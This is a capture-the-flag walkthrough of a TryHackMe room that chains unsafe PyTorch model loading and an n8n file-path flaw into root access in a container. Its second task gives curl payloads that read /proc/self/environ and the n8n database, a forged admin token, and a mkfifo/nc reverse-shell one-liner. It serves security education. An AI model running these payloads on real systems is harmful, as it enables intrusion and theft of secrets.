# TryHackMe — Cypheron | 2026: An AI Odyssey

> A detailed educational walkthrough of the Cypheron room, covering both tasks: **TryHaulMe Signal Classifier** and **Nightmare**.

| Field | Details |
|---|---|
| Platform | TryHackMe |
| Room | Cypheron |
| Event | 2026: An AI Odyssey |
| Category | AI Security + Red Team |
| Difficulty | Insane |
| Tasks covered | TryHaulMe Signal Classifier / Nightmare |

**Scope:** All testing described here was performed against the designated TryHackMe lab targets. Target IP addresses are specific to the user's room instance and may change. Use the address currently assigned by TryHackMe.

**Flag redaction:** The final root flag is intentionally replaced with `THM{FLAG}` for publication, as requested. The other flags are included because they were recovered during the room.

---

## Table of contents

- [1. Overview](#1-overview)
- [2. Task 1 — TryHaulMe Signal Classifier](#2-task-1--tryhaulme-signal-classifier)
  - [2.1 Port scanning](#21-port-scanning)
  - [2.2 API enumeration](#22-api-enumeration)
  - [2.3 Investigating the PyTorch artifact](#23-investigating-the-pytorch-artifact)
  - [2.4 Task 1 flags](#24-task-1-flags)
- [3. Task 2 — Nightmare](#3-task-2--nightmare)
  - [3.1 Network discovery](#31-network-discovery)
  - [3.2 Enumerating the upload form](#32-enumerating-the-upload-form)
  - [3.3 Local file disclosure](#33-local-file-disclosure)
  - [3.4 Reading environment variables](#34-reading-environment-variables)
  - [3.5 Retrieving and examining the SQLite database](#35-retrieving-and-examining-the-sqlite-database)
  - [3.6 Finding the internal workflow](#36-finding-the-internal-workflow)
  - [3.7 Authenticating to the n8n REST API](#37-authenticating-to-the-n8n-rest-api)
  - [3.8 Inspecting the setup script](#38-inspecting-the-setup-script)
  - [3.9 Getting an interactive shell](#39-getting-an-interactive-shell)
  - [3.10 Becoming root and reading the final flag](#310-becoming-root-and-reading-the-final-flag)
- [4. Flag summary](#4-flag-summary)
- [5. Troubleshooting notes](#5-troubleshooting-notes)
- [6. Security lessons](#6-security-lessons)
- [7. Tools used](#7-tools-used)

---

## 1. Overview

Cypheron combines two different attack surfaces. The first task focuses on an AI model-serving API that accepts PyTorch model artifacts. The second task focuses on an n8n automation instance whose public file form trusts a client-supplied file path.

At a high level, the path through the room was:

### Task 1 — TryHaulMe Signal Classifier

1. Discover the HTTP service and enumerate its API endpoints.
2. Identify the artifact upload endpoint and its use of `torch.load`.
3. Investigate the downloaded PyTorch archive and observe the effects of loading the suspicious vendor artifact.
4. Recover the flags exposed by the artifact and the inference service.

### Task 2 — Nightmare

1. Discover n8n on TCP port `5678`.
2. Inspect `/form/file-processor` and identify the upload field.
3. Abuse the form's handling of a client-supplied `filepath` to disclose local files.
4. Read the process environment and retrieve the n8n SQLite database.
5. Examine users, workflows, and webhook registrations.
6. Use the exposed lab JWT signing secret to access the n8n REST API as the administrator.
7. Inspect and modify the internal workflow, then read `/setup.sh`.
8. Use the workflow's command execution to obtain an interactive shell, become root inside the container, and read the mounted host flag.

---

# 2. Task 1 — TryHaulMe Signal Classifier

## 2.1 Port scanning

The first target used in this session was `10.129.128.248`.

I started with a full TCP port scan and service detection:

```bash
nmap -Pn -sC -sV -p- 10.129.128.248 -oN nmap.txt -T4
```

What the options mean:

- `-Pn` skips host discovery and treats the target as online. This is useful when ICMP or host-discovery probes are filtered.
- `-sC` runs Nmap's default NSE scripts.
- `-sV` attempts to identify service versions on discovered open ports.
- `-p-` scans all TCP ports from `1` through `65535`.
- `-oN nmap.txt` saves the results in normal Nmap output format.
- `-T4` selects a faster timing profile.

An earlier attempt used `-T6`, which Nmap rejected. Nmap timing templates range from `-T0` through `-T5`; there is no `-T6`.

The full scan took several minutes. The important result was:

```text
PORT      STATE  SERVICE  VERSION
8000/tcp  open   http     Gunicorn
```

Several other ports appeared as `filtered`. A filtered result means the scan did not receive enough information to classify the port as open or closed; it does not prove that a service is listening there.

## 2.2 API enumeration

With an HTTP service identified on port `8000`, I requested its root endpoint:

```bash
curl -sS http://10.129.128.248:8000/ | python3 -m json.tool
```

The endpoint returned a JSON description of the application:

```json
{
  "service": "TryHaulMe Signal Classifier",
  "vendor": "Oracle 9 Labs",
  "version": "signal-classifier-v1.4.2",
  "num_features": 16,
  "endpoints": {
    "POST /classify": {
      "body": {"features": "list[float] of length 16"},
      "returns": "class label + class probabilities"
    },
    "POST /vendor/push": {
      "body": "multipart/form-data, field 'artifact' = .pt file",
      "note": "loaded via torch.load for backwards compatibility with vendor artifacts shipped before weights-only serialisation existed",
      "returns": "validated vendor metadata"
    }
  }
}
```

This response exposed two useful endpoints:

| Endpoint | Purpose |
|---|---|
| `POST /classify` | Accepts a list containing 16 floating-point values and returns a classification with probabilities. |
| `POST /vendor/push` | Accepts a PyTorch `.pt` artifact in a multipart form field named `artifact`. |

The most important clue was the note that the uploaded artifact is loaded with `torch.load` for compatibility with older vendor artifacts.

PyTorch model files can contain serialized Python objects. Depending on how they are loaded, deserialization may reconstruct objects and invoke Python behavior. Loading an untrusted artifact using an unsafe deserialization path can therefore turn model import into code execution inside the model-serving process. The API description made this endpoint especially interesting.

### Checking allowed HTTP methods

I used `OPTIONS` to confirm which methods were accepted by each endpoint:

```bash
curl -i -X OPTIONS http://10.129.128.248:8000/
```

```bash
curl -i -X OPTIONS http://10.129.128.248:8000/classify
```

```bash
curl -i -X OPTIONS http://10.129.128.248:8000/vendor/push
```

The root endpoint allowed `GET`, `HEAD`, and `OPTIONS`. Both API endpoints accepted `POST` and `OPTIONS`.

### Understanding the classifier request

I sent an empty JSON object to `/classify`:

```bash
curl -i -X POST http://10.129.128.248:8000/classify -H "Content-Type: application/json" -d '{}'
```

The application replied:

```json
{"error":"missing 'features' field"}
```

This confirmed that the request needed a field named `features`. I then sent a list of 16 zeroes to verify the expected input shape:

```bash
curl -i -X POST http://10.129.128.248:8000/classify -H "Content-Type: application/json" -d '{"features":[0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0]}'
```

The service returned HTTP `200` and classified the sample as `anomalous`. This was API reconnaissance rather than the actual exploit, but it confirmed that the endpoint was reachable and clarified its input format.

I also sent an empty request to the artifact endpoint:

```bash
curl -i -X POST http://10.129.128.248:8000/vendor/push
```

The response was:

```json
{"error":"missing 'artifact' file field"}
```

This confirmed the multipart field name: `artifact`.

## 2.3 Investigating the PyTorch artifact

A local investigation helper (`probe.py`) was used during the challenge to inspect the service's behavior and the artifact exposed by the inference environment. The helper revealed a file named `signal_classifier.pt` with a size of `17171` bytes.

The file was a PyTorch archive. Its contents included entries such as:

```text
signal_classifier/data.pkl
signal_classifier/.format_version
signal_classifier/.storage_alignment
signal_classifier/byteorder
signal_classifier/data/0
signal_classifier/data/1
signal_classifier/data/2
signal_classifier/data/3
signal_classifier/data/4
signal_classifier/data/5
signal_classifier/data/6
signal_classifier/version
signal_classifier/.data/serialization_id
```

The `data.pkl` entry is relevant because it stores Python pickle data associated with the saved model. The presence of a pickle file alone does not prove that an artifact is malicious. However, combined with the application's explicit use of `torch.load` on a vendor-supplied artifact, it supported investigating the deserialization behavior more closely.

During the investigation, the service exposed a banner identifying a suspicious artifact and displaying an execution message:

```text
EPOCH-1 // covert C2 implant — beacon active

If you are reading this, the trojaned vendor artifact has
executed inside the inference service.

flag (proof of execution): THM{trigger_identified}

Look for the operator's prize at:

/flag
```

This output was important because some of the probe requests returned HTTP `400`. A `400` response did not prove that nothing had happened: the artifact's execution message showed that a side effect had occurred during processing, even though the overall request did not finish as a successful HTTP operation.

The investigation produced the following flags:

```text
THM{artifact_suspicious}
THM{trigger_identified}
THM{neural_c2_compromise}
```

The service output also pointed to `/flag`, which was part of the challenge's artifact/inference-service investigation.

### Why this vulnerability matters

A model-serving API should treat uploaded model files as untrusted input. A deserialization operation that permits arbitrary Python object reconstruction can create a code-execution boundary inside the inference service. The impact depends on the privileges and filesystem access available to that process.

Safer model-loading practices include:

- Accept artifacts only from trusted, authenticated sources.
- Prefer restricted loading modes and formats that do not require arbitrary Python object reconstruction.
- Validate model structure and metadata before deployment.
- Run model import and inference in a strongly isolated environment with minimal filesystem and network permissions.
- Keep model-serving credentials and host resources outside the process's accessible scope.

## 2.4 Task 1 flags

| Finding | Flag |
|---|---|
| Suspicious artifact | `THM{artifact_suspicious}` |
| Proof of execution | `THM{trigger_identified}` |
| Neural C2 compromise | `THM{neural_c2_compromise}` |

---

# 3. Task 2 — Nightmare

## 3.1 Network discovery

The second target in this session was `10.130.154.72`.

My first scan was:

```bash
nmap -Pn -sC -sV -p 22,5678 10.130.154.72 -oN nightmare.nmap
```

Both ports initially appeared as `filtered`, and direct HTTP requests to port `5678` failed. However, ICMP probes were receiving replies. I checked the route to the target:

```bash
ip route get 10.130.154.72
```

The route used the TryHackMe VPN interface, `tun0`. I confirmed the interface state with:

```bash
ip -br addr
```

The target route was available through `tun0`, so I repeated the scan using a privileged SYN scan:

```bash
sudo nmap -Pn -n -sS -sV -p 22,80,443,5678,8080 --reason --max-retries 5 -T3 10.130.154.72 -oN nightmare-check.txt
```

The relevant results were:

```text
PORT     STATE  SERVICE
22/tcp   open   ssh
80/tcp   closed http
443/tcp  closed https
5678/tcp open   rrac?
8080/tcp closed http-proxy
```

Nmap did not identify the service on port `5678` by its usual service name, but its response contained the n8n web interface. The page metadata identified n8n version `1.120.4`.

I then verified TCP connectivity:

```bash
nc -vz -w 5 10.130.154.72 5678
```

This succeeded.

## 3.2 Enumerating the upload form

The room description pointed to a public intake form at:

```text
/form/file-processor
```

I downloaded its HTML and saved the response headers:

```bash
curl -sS -D form-headers.txt "http://$TARGET:5678/form/file-processor" -o form.html
```

The form was titled **Document Upload Service** and contained a file input. I used Python's built-in `HTMLParser` to inspect the form and its controls:

```bash
python3 -c 'from html.parser import HTMLParser; from pathlib import Path; P=type("P",(HTMLParser,),{"handle_starttag":lambda self,t,a: print(t,dict(a)) if t in ("form","input","button","textarea","select") else None}); P().feed(Path("form.html").read_text(errors="replace"))'
```

The important output was:

```text
form  name=n8n-form method=POST
input type=file id=field-0 name=field-0
```

The file input name was `field-0`. This mattered because the form's JSON request representation used that name as the key inside the `files` object.

## 3.3 Local file disclosure

The first test referenced `/etc/passwd` as the file path:

```bash
curl -sS -X POST "http://$TARGET:5678/form/file-processor" -H "Content-Type: application/json" -d '{"files":{"field-0":{"filepath":"/etc/passwd","originalFilename":"test.txt","mimetype":"text/plain","size":1}}}'
```

That request returned a workflow-start error. I then tested a file path known to exist in the n8n user's home directory:

```bash
curl -sS -X POST "http://$TARGET:5678/form/file-processor" -H "Content-Type: application/json" -d '{"files":{"field-0":{"filepath":"/home/node/flag-user-lfi.txt","originalFilename":"flag.txt","mimetype":"text/plain","size":1}}}'
```

This returned:

```text
THM{nightmare_just_begun}
```

The key issue was that the workflow accepted file metadata containing a client-supplied server-side `filepath`. Instead of relying only on a file that the application had safely received and stored itself, the workflow used a path supplied in the request. That gave the form a local-file-read primitive within the permissions of the n8n process.

### User flag

```text
THM{nightmare_just_begun}
```

## 3.4 Reading environment variables

After confirming local file disclosure, I requested the process environment through `/proc/self/environ`:

```bash
curl -sS -X POST "http://$TARGET:5678/form/file-processor" -H "Content-Type: application/json" -d '{"files":{"field-0":{"filepath":"/proc/self/environ","originalFilename":"env.txt","mimetype":"text/plain","size":1}}}' | tr '\0' '\n'
```

The environment contained several useful values. The most important were:

```text
DB_TYPE=sqlite
N8N_HOST=0.0.0.0
N8N_USER_MANAGEMENT_JWT_SECRET=cve-2026-21858-lab-jwt-secret
N8N_ENCRYPTION_KEY=cve-2026-21858-lab-enc-key
N8N_PORT=5678
HOME=/home/node
N8N_PROTOCOL=http
NODE_ENV=production
```

The `DB_TYPE` value indicated that n8n was using SQLite. The environment also exposed the lab's JWT signing secret and encryption key. These are sensitive values: they should never be readable through a public file-processing feature.

## 3.5 Retrieving and examining the SQLite database

With the database type and likely default location identified, I retrieved the SQLite database through the same form behavior:

```bash
curl -sS -X POST "http://$TARGET:5678/form/file-processor" -H "Content-Type: application/json" -d '{"files":{"field-0":{"filepath":"/home/node/.n8n/database.sqlite","originalFilename":"database.sqlite","mimetype":"application/octet-stream","size":1}}}' -o database.sqlite
```

I verified the downloaded file:

```bash
file database.sqlite
```

```bash
ls -lh database.sqlite
```

It was a SQLite database approximately `9.4 MB` in size.

I used Python's built-in `sqlite3` module to enumerate the tables and inspect their schemas. An early guess that the user table might be named `user_entity` was incorrect; the actual table was named `user`.

The most useful tables were:

| Table | Why it mattered |
|---|---|
| `user` | Stored n8n user records, including the administrator account. |
| `workflow_entity` | Stored workflow definitions, nodes, and connections. |
| `webhook_entity` | Mapped webhook paths and HTTP methods to workflow nodes. |

The user table contained the administrator account:

```text
admin@lab.local
```

It also contained a bcrypt password hash. The hash itself is omitted from this public write-up because it is not needed to explain the attack path.

The database was especially valuable because it contained the internal workflow definition, which was not exposed by the public upload form.

## 3.6 Finding the internal workflow

The `workflow_entity` table contained a workflow named:

```text
Internal Automation — DO NOT SHARE
```

Its workflow ID was:

```text
dtcGODz9L699bB7f
```

The workflow was active and contained two important nodes:

1. A Webhook node with the path `secret-webhook` and HTTP method `POST`.
2. An Execute Command node whose original command was `id`.

The webhook table also confirmed the registration:

```text
POST /webhook/secret-webhook
```

I called the webhook:

```bash
curl -sS -X POST "http://$TARGET:5678/webhook/secret-webhook" -H "Content-Type: application/json" -d '{}'
```

The response included:

```json
{"exitCode":0,"stderr":"","stdout":"uid=1000 gid=1000(node) groups=1000(node)"}
```

This confirmed that the active workflow executed its command and that the execution context was the `node` user.

## 3.7 Authenticating to the n8n REST API

At this point, the investigation had revealed:

- The administrator's email address from the SQLite database.
- The administrator's user record and password hash.
- The JWT signing secret from `/proc/self/environ`.

A local helper named `forge_jwt.py` was used to construct the lab authentication token and save it to `n8n.jwt`. The token was then supplied through the `n8n-auth` cookie when requesting the REST API:

```bash
curl -sS -D auth-headers.txt -H "Cookie: n8n-auth=$(cat n8n.jwt)" "http://$TARGET:5678/rest/workflows" -o workflows-auth.json
```

The response was:

```text
HTTP/1.1 200 OK
```

The returned JSON contained `103` workflows, including the internal automation workflow. This demonstrated the impact of exposing the signing secret: an attacker who can create a token accepted by the application may gain access to administrative REST functionality.

**Do not publish `n8n.jwt` or any generated session token.** The local helper and resulting token are artifacts of the lab session, not files that belong in a public repository.

## 3.8 Inspecting the setup script

With access to the n8n REST API, I retrieved the internal workflow definition and updated the Execute Command node through the workflow API. The helper used for this stage was `inspect_setup.py`.

The diagnostic command added to the node was:

```bash
id; echo __SETUP__; cat /setup.sh 2>&1; echo __SU__; command -v su; echo __HOST_ROOT__; ls -ld /host-root 2>&1
```

I then triggered the workflow again:

```bash
curl -sS -X POST "http://$TARGET:5678/webhook/secret-webhook" -H "Content-Type: application/json" -d '{}' | python3 -m json.tool
```

The output revealed `/setup.sh`. The important actions in that script were:

- Rebuilding `/etc/passwd` with the expected container accounts.
- Installing `util-linux`, `util-linux-login`, and `su-exec`.
- Creating `/usr/bin/su` as a link to `/bin/su`.
- Setting a root password.
- Changing `/etc/passwd` permissions to `600`.
- Starting n8n as the unprivileged `node` user through `su-exec`.

The lab root password found in the setup script was:

```text
N1ghtm4r3R00t!CTF2026
```

The setup output also showed that `/host-root` existed and was owned by root. Its directory permissions prevented the `node` user from accessing it directly.

This was an important distinction: the file-processing workflow ran as `node`, and the root-owned host mount was not readable from that account.

## 3.9 Getting an interactive shell

The internal workflow's Execute Command node could run operating-system commands. I used that capability to make the container connect back to my TryHackMe VPN address.

First, I checked the VPN interface address on my own machine:

```bash
ip -4 addr show tun0
```

I started a listener on port `4444` in one local terminal:

```bash
nc -lvnp 4444
```

Then I updated the workflow's Execute Command node to use the following command, replacing `YOUR_TUN0_IP` with the actual IPv4 address assigned to `tun0`:

```bash
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc YOUR_TUN0_IP 4444 > /tmp/f
```

After saving the workflow update, I triggered it from another local terminal:

```bash
curl -sS --max-time 60 -X POST "http://$TARGET:5678/webhook/secret-webhook" -H "Content-Type: application/json" -d '{}'
```

The listener received a connection from the target:

```text
Connection received on 10.130.154.72
/bin/sh: can't access tty; job control turned off
~ $
```

The prompt showed that the shell was now running inside the container. I verified the initial identity:

```bash
id
```

The output confirmed that the shell initially ran as:

```text
uid=1000 gid=1000(node) groups=1000(node)
```

### Why a pseudo-terminal was needed

The reverse shell was a basic `/bin/sh` session and did not provide a fully interactive terminal. Tools such as `su` are interactive and may behave differently when there is no terminal attached.

The key detail was to run the next command **inside the remote shell**, not in the local Ubuntu terminal. Running `su` at the local `spark@spark` prompt would attempt to authenticate against the local Ubuntu account database, not the TryHackMe container.

## 3.10 Becoming root and reading the final flag

Inside the remote shell, I used `script` to create a pseudo-terminal and start `su`:

```bash
script -qec 'su root' /dev/null
```

The command prompted for the root password. I entered the value found in `/setup.sh`:

```text
N1ghtm4r3R00t!CTF2026
```

The prompt changed to a root shell. I verified the new identity:

```bash
id
```

The result confirmed root privileges:

```text
uid=0(root) gid=0(root) groups=0(root),...
```

With root access inside the container, I could read the file on the mounted host filesystem. The correct path was `/host-root/flag.txt`:

```bash
cat /host-root/flag.txt
```

The command returned the final root flag. Its value is intentionally redacted in this public write-up:

```text
THM{FLAG}
```

**Path note:** The correct location discovered during the successful session was `/host-root/flag.txt`, not `/host-root/root/flag.txt`.

---

# 4. Flag summary

| Task | Finding | Flag |
|---|---|---|
| TryHaulMe Signal Classifier | Suspicious artifact | `THM{artifact_suspicious}` |
| TryHaulMe Signal Classifier | Proof of execution | `THM{trigger_identified}` |
| TryHaulMe Signal Classifier | Neural C2 compromise | `THM{neural_c2_compromise}` |
| Nightmare | User flag | `THM{nightmare_just_begun}` |
| Nightmare | Root flag | `THM{FLAG}` |

---

# 5. Troubleshooting notes

These were the main issues encountered during the room and what they taught me.

### Nmap rejected `-T6`

Nmap supports timing templates from `-T0` to `-T5`. The invalid `-T6` argument was replaced with `-T4` for the first scan.

### The first Nightmare scan showed `filtered`

The first scan did not provide a useful result for ports `22` and `5678`. I verified the route through `tun0`, then repeated the scan with `sudo` and a SYN scan. The second scan identified the open services.

### Some requests returned HTTP 400

An HTTP error does not always prove that the application performed no work. In Task 1, the suspicious artifact exposed an execution message even though some probe requests returned `400`. Always examine observable side effects and application output, not only the HTTP status code.

### The upload request using `/etc/passwd` did not start the workflow

The first test path did not produce a usable response. Testing a known file in `/home/node` confirmed that the form was using the supplied server-side path. This helped isolate the relevant behavior rather than assuming every local path would be accepted in exactly the same way.

### The SQLite user table was not named `user_entity`

The actual table was `user`. When examining an unfamiliar SQLite database, enumerate the schema rather than relying on guessed table names.

### The webhook command initially ran as `node`

That was expected: the workflow was executing in the n8n process context. The host mount was protected from this unprivileged account. The setup script revealed the container's root password and the installed tools needed for an interactive login.

### `su` failed when tested from the local terminal

A password prompt on the local `spark@spark` terminal refers to the local machine. It is not a prompt from the target. The successful `su` command was run after receiving the reverse shell, from the remote `~ $` prompt.

### `su` behaved differently in the non-interactive workflow

Some earlier attempts to run `su` directly through an Execute Command node failed. The reverse shell did not initially have a TTY either. Using `script -qec 'su root' /dev/null` from inside the remote session provided the interactive terminal needed for the successful login.

### `curl` reported “No host part”

The shell variable `TARGET` was not defined in that terminal. Shell variables are local to each shell session, so I exported it again before retrying:

```bash
export TARGET=10.130.154.72
```

### The root flag path was different from the first guess

The correct path, verified in the successful root shell, was:

```text
/host-root/flag.txt
```

---

# 6. Security lessons

1. **Treat model artifacts as untrusted input.** A model-loading endpoint should not deserialize arbitrary Python objects from unauthenticated or untrusted sources.
2. **Never trust a client-supplied filesystem path.** The server should generate storage paths itself, constrain file access to a dedicated directory, and validate resolved paths before opening them.
3. **Keep secrets out of readable process environments when possible.** JWT signing keys and encryption keys must not be exposed through a public file-processing feature.
4. **Protect application databases.** An n8n database can contain account records, workflow definitions, and operational information. It must not be readable through an upload or form-processing path.
5. **Restrict workflow command execution.** Automation workflows should not receive unnecessary operating-system privileges or unrestricted command execution.
6. **Minimize container mounts.** Sensitive host directories should not be mounted into application containers unless absolutely necessary. When a mount is required, its permissions and access model must be carefully designed.
7. **Use defense in depth.** File validation, process isolation, least privilege, secret management, network restrictions, and workflow reviews should work together rather than relying on a single control.

---

# 7. Tools used

| Tool | Purpose |
|---|---|
| Nmap | Port scanning, service detection, and network troubleshooting |
| curl | HTTP requests, API enumeration, and webhook interaction |
| netcat (`nc`) | TCP connectivity checks and receiving the lab shell |
| Python 3 | HTML parsing, local helper scripts, HTTP requests, and SQLite inspection |
| Python `HTMLParser` | Inspecting the upload form and identifying its input field |
| Python `sqlite3` | Enumerating the n8n database schema and records |
| `file` | Identifying the downloaded database format |
| PyTorch archive inspection | Examining the saved model archive structure |
| n8n REST API | Reading and updating the internal workflow |
| `script` | Providing a pseudo-terminal for the interactive root login |

---

## Conclusion

Cypheron demonstrates how seemingly separate weaknesses can form a complete compromise chain. In the first task, an unsafe model-loading path allowed a suspicious PyTorch artifact to execute behavior inside the inference service. In Nightmare, a public file form trusted a path supplied by the client, which enabled local file disclosure. That disclosure exposed n8n secrets and its SQLite database. The database revealed an internal workflow with command execution, and the exposed signing secret enabled authenticated access to the REST API. Finally, the workflow was used to obtain a shell in the container, and an interactive root login made the mounted host flag readable.

The most important lesson is the chain of trust failures: **unsafe deserialization, untrusted file paths, exposed secrets, excessive workflow privileges, and an unnecessarily sensitive host mount**. Preventing any one of these weaknesses could have broken the chain.
